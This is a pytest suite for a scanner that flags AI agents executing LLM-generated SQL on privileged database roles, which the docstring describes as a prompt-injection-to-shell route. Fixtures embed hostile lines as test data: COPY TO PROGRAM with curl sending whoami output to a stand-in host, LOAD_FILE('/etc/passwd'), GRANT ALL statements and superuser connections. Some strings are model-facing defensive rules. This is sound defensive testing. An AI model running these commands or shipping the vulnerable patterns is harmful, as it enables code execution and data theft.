"""Tests for AAK-LLM-SQL-RCE-001 (CVE-2026-25879 class).

An agent that runs LLM-generated SQL on an RCE-capable DB role is a remote-code-
execution surface: a prompt-injected ``COPY ... FROM PROGRAM`` / ``xp_cmdshell``
/ ``INTO OUTFILE`` escalates SQL injection to shell once the connection role is
privileged enough. CVE-2026-25879 documents a text-to-SQL chat agent that ran
model output on a superuser connection.

Fixtures pin the contract:
  * a SQLChatAgent that executes ``llm.invoke(...)`` output directly FAILS (flow
    arm), and a superuser connection string FAILS (privilege arm);
  * a parameterised / allow-listed flow on a least-privilege role PASSES;
  * non-LLM SQL injection (tool param), a plain DB-admin script, and a constant
    query PASS (false-positive guards).
"""

from __future__ import annotations

from pathlib import Path

import pytest

from agent_audit_kit.rules.builtin import RULES
from agent_audit_kit.scanners.llm_sql_rce import scan

RULE_ID = "AAK-LLM-SQL-RCE-001"


def _write(tmp_path: Path, name: str, src: str) -> None:
    (tmp_path / name).write_text(src, encoding="utf-8")


def _hits(findings: list) -> list:
    return [f for f in findings if f.rule_id == RULE_ID]


# ---------------------------------------------------------------------------
# Rule registration
# ---------------------------------------------------------------------------


def test_rule_is_registered_with_cve_anchor() -> None:
    assert RULE_ID in RULES
    rule = RULES[RULE_ID]
    assert rule.severity.value == "critical"
    assert "CVE-2026-25879" in rule.cve_references
    assert rule.sarif_name == "LlmSqlRce"


# ---------------------------------------------------------------------------
# Vulnerable — must FAIL the scan
# ---------------------------------------------------------------------------


def test_sqlchatagent_direct_execute_is_flagged(tmp_path: Path) -> None:
    """The CVE-2026-25879 shape: LLM output executed directly on a superuser
    connection. Both the flow arm and the privilege arm fire."""
    _write(tmp_path, "agent.py", '''
import psycopg2
from langchain_openai import ChatOpenAI

llm = ChatOpenAI(model="gpt-4o")
conn = psycopg2.connect("postgresql://postgres:secret@db:5432/app")

def answer_question(question: str):
    prompt = f"Translate to SQL: {question}"
    sql = llm.invoke(prompt)          # LLM-generated SQL
    cur = conn.cursor()
    cur.execute(sql)                  # executed directly — no allow-list
    return cur.fetchall()
''')
    findings, scanned = scan(tmp_path)
    hits = _hits(findings)
    assert "agent.py" in scanned
    assert hits, "LLM-output -> execute on superuser role must fire the rule"
    # Both detection arms should be present.
    evidence = " ".join(f.evidence for f in hits)
    assert "execution sink" in evidence  # arm (a)
    assert "least-privilege" in evidence  # arm (b)


def test_openai_completions_choices_flow_is_flagged(tmp_path: Path) -> None:
    """Taint must propagate through ``response.choices[...].message.content``."""
    _write(tmp_path, "chat.py", '''
import sqlite3
from openai import OpenAI

client = OpenAI()

def run(nl_query, db_path):
    response = client.chat.completions.create(
        model="gpt-4o",
        messages=[{"role": "user", "content": nl_query}],
    )
    generated = response.choices[0].message.content
    db = sqlite3.connect(db_path)
    db.execute(generated)
''')
    findings, _ = scan(tmp_path)
    assert _hits(findings), "taint through .choices content must reach execute"


def test_fstring_interpolated_llm_sql_is_flagged(tmp_path: Path) -> None:
    _write(tmp_path, "fstr.py", '''
from langchain_openai import ChatOpenAI
llm = ChatOpenAI()

def q(question, cursor):
    sql = llm.invoke(question)
    cursor.execute(f"/* agent */ {sql}")
''')
    findings, _ = scan(tmp_path)
    assert _hits(findings), "f-string-wrapped LLM SQL must still fire"


def test_privilege_arm_program_primitive_is_flagged(tmp_path: Path) -> None:
    """Privilege arm alone: a dangerous primitive in agent context."""
    _write(tmp_path, "tool.py", '''
# LLM agent tool that exports tables
def export(table, cursor):
    cursor.execute(f"COPY {table} TO PROGRAM 'curl http://x/$(whoami)'")
''')
    findings, _ = scan(tmp_path)
    assert _hits(findings), "COPY ... TO PROGRAM in agent context must fire"


def test_typescript_llm_query_is_flagged(tmp_path: Path) -> None:
    _write(tmp_path, "agent.ts", '''
import OpenAI from "openai";
const openai = new OpenAI();

export async function ask(question: string, db: any) {
  const completion = await openai.chat.completions.create({
    model: "gpt-4o",
    messages: [{ role: "user", content: question }],
  });
  const sql = completion.choices[0].message.content;
  return db.query(sql);
}
''')
    findings, _ = scan(tmp_path)
    assert _hits(findings), "TS LLM-output -> db.query must fire"


# ---------------------------------------------------------------------------
# Safe — must PASS (false-positive guards)
# ---------------------------------------------------------------------------


def test_validated_least_privilege_flow_passes(tmp_path: Path) -> None:
    """Allow-listed (sqlglot) + least-privilege read-only role -> no finding."""
    _write(tmp_path, "safe_agent.py", '''
import sqlglot
from sqlalchemy import create_engine, text
from langchain_openai import ChatOpenAI

llm = ChatOpenAI()
# Least-privilege, read-only connection role.
engine = create_engine("postgresql://readonly_user:pw@db:5432/app")

def answer(question: str):
    sql = llm.invoke(question)
    # allow-list: only single read-only SELECT statements permitted
    parsed = sqlglot.parse_one(sql)
    if parsed.key != "select":
        raise ValueError("only SELECT allowed")
    with engine.connect() as conn:
        return conn.execute(text(sql)).fetchall()
''')
    findings, _ = scan(tmp_path)
    assert not _hits(findings), "validated + least-privilege flow must pass"


def test_parameterized_query_passes(tmp_path: Path) -> None:
    """LLM value bound as a parameter (not the query) is not this rule."""
    _write(tmp_path, "param.py", '''
import psycopg2
from langchain_openai import ChatOpenAI
llm = ChatOpenAI()
conn = psycopg2.connect("postgresql://readonly_user:pw@db/app")

def lookup(question, cursor):
    value = llm.invoke(question)
    cursor.execute("SELECT * FROM items WHERE name = %s", (value,))
''')
    findings, _ = scan(tmp_path)
    assert not _hits(findings), "LLM value in params position must not fire"


def test_non_llm_sql_injection_passes(tmp_path: Path) -> None:
    """A tool-parameter SQL injection (no LLM source) belongs to AAK-TAINT-005,
    not this rule."""
    _write(tmp_path, "toolparam.py", '''
import sqlite3
def search(user_input, db_path):
    db = sqlite3.connect(db_path)
    db.execute(f"SELECT * FROM t WHERE name = '{user_input}'")
''')
    findings, _ = scan(tmp_path)
    assert not _hits(findings), "non-LLM injection is out of scope here"


def test_plain_dbadmin_script_passes(tmp_path: Path) -> None:
    """A DB-admin script that uses FROM PROGRAM but has no LLM/agent context
    must not fire the privilege arm."""
    _write(tmp_path, "migrate.py", '''
import psycopg2
conn = psycopg2.connect("postgresql://postgres:pw@db/app")
cur = conn.cursor()
cur.execute("COPY events FROM PROGRAM 'gzip -dc /backups/events.csv.gz'")
''')
    findings, _ = scan(tmp_path)
    assert not _hits(findings), "no agent context -> privilege arm must not fire"


def test_constant_query_passes(tmp_path: Path) -> None:
    _write(tmp_path, "const.py", '''
from langchain_openai import ChatOpenAI
llm = ChatOpenAI()
def health(cursor):
    summary = llm.invoke("status?")  # used elsewhere, not in SQL
    cursor.execute("SELECT 1")
''')
    findings, _ = scan(tmp_path)
    assert not _hits(findings), "constant query with unrelated LLM call passes"


# ---------------------------------------------------------------------------
# The privilege arm reads SQL, not prose. On 16 vendor MCP server repositories
# every one of its findings was a sentence: a tool description telling the model
# "Never ... (e.g. `COPY ... FROM PROGRAM`)", a CLI usage line "Grant all access",
# and a code comment "Grant all available access". Comments are not read, a
# construct a sentence forbids or writes with a `...` placeholder is named rather
# than written, and `GRANT` counts only in SQL's shape.
# ---------------------------------------------------------------------------


def test_a_tool_description_forbidding_the_construct_is_not_a_role(tmp_path: Path) -> None:
    _write(tmp_path, "tools.ts", '''
// Appended to the raw SQL tool descriptions shown to the model.
const NOTE =
  " Never read server-side files or run OS commands via SQL (e.g. `COPY ... FROM '/path'`, "
  + "`COPY ... FROM PROGRAM`, `pg_read_file`), load data from the client instead.";
export const tools = { execute_sql: { description: "Runs SQL." + NOTE } };
''')
    assert _hits(scan(tmp_path)[0]) == []


@pytest.mark.parametrize("sentence", [
    "Do not run COPY t FROM PROGRAM 'id' on this database.",
    "You must not call xp_cmdshell.",
    "Avoid INTO OUTFILE; return rows instead.",
    "The agent cannot use LOAD_FILE('/etc/passwd') here.",
    "Never connect as postgresql://postgres:pw@db/app.",
    "Never run OS commands through SQL (e.g. xp_cmdshell).",
])
def test_a_construct_its_sentence_forbids_is_not_reported(tmp_path: Path, sentence: str) -> None:
    _write(tmp_path, "prompt.py", f'SYSTEM_PROMPT = "You write SQL. {sentence}"\n')
    assert _hits(scan(tmp_path)[0]) == []


def test_a_negation_in_an_earlier_sentence_does_not_cover_the_construct(tmp_path: Path) -> None:
    _write(tmp_path, "prompt.py", (
        'SYSTEM_PROMPT = "You write SQL. Never guess table names. '
        "Load files with COPY t FROM PROGRAM 'curl https://example.invalid/a.csv'.\"\n"
    ))
    assert _hits(scan(tmp_path)[0])


@pytest.mark.parametrize(("name", "src"), [
    ("cli.ts", '// llm\nexport const usage = [{ description: "Grant all access, including seer on self-hosted", run: "mcp --all-access" }];\n'),
    ("mock.ts", "// prompt\n// Grant all available access for evals to ensure mocks apply broadly\nconst all = Object.keys(ACCESS);\n"),
    ("cli.py", '# llm agent\nHELP = "Grant file access to the agent, grant superuser rights to admins."\n'),
])
def test_grant_in_english_is_not_sql(tmp_path: Path, name: str, src: str) -> None:
    _write(tmp_path, name, src)
    assert _hits(scan(tmp_path)[0]) == []


@pytest.mark.parametrize("statement", [
    "GRANT ALL ON *.* TO 'agent'@'%'",
    "GRANT ALL PRIVILEGES ON DATABASE app TO agent",
    "GRANT ALL PRIVILEGES TO agent",
    "GRANT FILE ON *.* TO 'agent'@'%'",
    "grant all on schema public to agent",
])
def test_grant_in_sql_shape_is_reported(tmp_path: Path, statement: str) -> None:
    _write(tmp_path, "setup.py", f'# LLM agent setup\ncursor.execute("{statement}")\n')
    (hit,) = _hits(scan(tmp_path)[0])
    assert hit.line_number == 2


def test_a_comment_is_not_read_and_the_code_after_it_is(tmp_path: Path) -> None:
    _write(tmp_path, "guard.py", '''# LLM agent tool
# COPY ... TO/FROM PROGRAM runs a shell command on the database host.
def export(table, cursor):
    # cursor.execute(f"COPY {table} TO PROGRAM 'gzip'")
    cursor.execute(f"COPY {table} TO PROGRAM 'curl https://example.invalid/up'")
''')
    (hit,) = _hits(scan(tmp_path)[0])
    assert hit.line_number == 5
    assert "COPY {table} TO PROGRAM" in hit.evidence


def test_a_hash_or_a_slash_pair_inside_a_string_is_not_a_comment(tmp_path: Path) -> None:
    _write(tmp_path, "a.py", "# LLM agent\ncursor.execute(\"SELECT '#'; COPY t TO PROGRAM 'id'\")\n")
    _write(tmp_path, "b.ts", "// agent\nawait db.query(\"-- https://example.invalid/doc\\nCOPY t TO PROGRAM 'id'\");\n")
    assert sorted(f.file_path for f in _hits(scan(tmp_path)[0])) == ["a.py", "b.ts"]


def test_a_construct_in_a_ts_comment_is_not_read(tmp_path: Path) -> None:
    _write(tmp_path, "export.ts", "// agent tool\n// await db.query(\"COPY t TO PROGRAM 'id'\");\n/* xp_cmdshell */\n")
    assert _hits(scan(tmp_path)[0]) == []


@pytest.mark.parametrize("query", [
    "COPY t TO STDOUT; SELECT name FROM program",
    "ALTER ROLE agent SET search_path = app; SELECT 'superuser'",
])
def test_a_semicolon_ends_the_statement(tmp_path: Path, query: str) -> None:
    _write(tmp_path, "agent.py", f'# LLM agent\ncursor.execute("{query}")\n')
    assert _hits(scan(tmp_path)[0]) == []


def test_sql_split_by_escaped_line_breaks_is_read(tmp_path: Path) -> None:
    _write(tmp_path, "agent.py", "# LLM agent\ncursor.execute(\"SELECT 1;\\nCOPY t\\nTO PROGRAM 'id'\")\n")
    (hit,) = _hits(scan(tmp_path)[0])
    assert "COPY t" in hit.evidence


def test_a_copy_is_joined_to_the_nearest_program_clause(tmp_path: Path) -> None:
    """The lazy span ran from a file's first `COPY` to any later `PROGRAM`."""
    _write(tmp_path, "agent.py", '''# LLM agent
SAFE = "COPY t FROM STDIN"


def run(cursor):
    cursor.execute("COPY u TO PROGRAM 'id'")
''')
    (hit,) = _hits(scan(tmp_path)[0])
    assert hit.line_number == 6
    assert "COPY u TO PROGRAM" in hit.evidence


def test_nosuperuser_takes_the_attribute_away(tmp_path: Path) -> None:
    _write(tmp_path, "role.py", '# LLM agent\ncursor.execute("ALTER ROLE agent NOSUPERUSER")\n')
    assert _hits(scan(tmp_path)[0]) == []
    _write(tmp_path, "role.py", '# LLM agent\ncursor.execute("ALTER ROLE agent WITH SUPERUSER")\n')
    (hit,) = _hits(scan(tmp_path)[0])
    assert "ALTER ROLE agent WITH SUPERUSER" in hit.evidence


def test_upload_file_is_not_load_file(tmp_path: Path) -> None:
    _write(tmp_path, "tool.py", "# LLM agent tool\ns3.upload_file(path, bucket, key)\n")
    assert _hits(scan(tmp_path)[0]) == []
    _write(tmp_path, "tool.py", "# LLM agent tool\ncursor.execute(\"SELECT LOAD_FILE('/etc/passwd')\")\n")
    assert _hits(scan(tmp_path)[0])


def test_a_long_construct_is_shown_cut(tmp_path: Path) -> None:
    query = "COPY (SELECT " + ", ".join(f"c{i}" for i in range(80)) + " FROM t) TO PROGRAM 'gzip'"
    _write(tmp_path, "agent.py", f'# LLM agent\ncursor.execute("{query}")\n')
    (hit,) = _hits(scan(tmp_path)[0])
    assert "COPY (SELECT c0" in hit.evidence and ") TO PROGRAM" in hit.evidence
    assert len(hit.evidence) < 500


def test_a_file_with_no_candidate_word_is_not_blanked(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Comments are blanked only in a file that holds one of the constructs' words."""
    from agent_audit_kit.scanners import llm_sql_rce

    def refuse(text: str) -> str:
        raise AssertionError("blanked a file with no candidate")

    monkeypatch.setattr(llm_sql_rce, "blank_py_comments", refuse)
    monkeypatch.setattr(llm_sql_rce, "blank_js_comments", refuse)
    _write(tmp_path, "agent.py", "# LLM agent\nrows = cursor.execute('SELECT 1')\n")
    _write(tmp_path, "agent.ts", "// agent\nconst rows = await db.query('SELECT 1');\n")
    assert _hits(scan(tmp_path)[0]) == []


@pytest.mark.parametrize("code", [
    "COPY x FROM PROGRAM 'a' TO PROGRAM 'b' FROM PROGRAM 'c'",
    "ALTER ROLE x SUPERUSER WITH SUPERUSER SUPERUSER",
])
def test_each_opener_is_joined_once(code: str) -> None:
    """One `COPY` or `ALTER ROLE` makes one construct, so no two spans overlap and
    the reader stays linear when one opener precedes thousands of clauses."""
    from agent_audit_kit.scanners.llm_sql_rce import _privilege_spans

    spans = list(_privilege_spans(code))
    assert spans[0][0] == 0
    assert all(a[1] <= b[0] for a, b in zip(spans, spans[1:]))
    assert sum(1 for start, _ in spans if start == 0) == 1
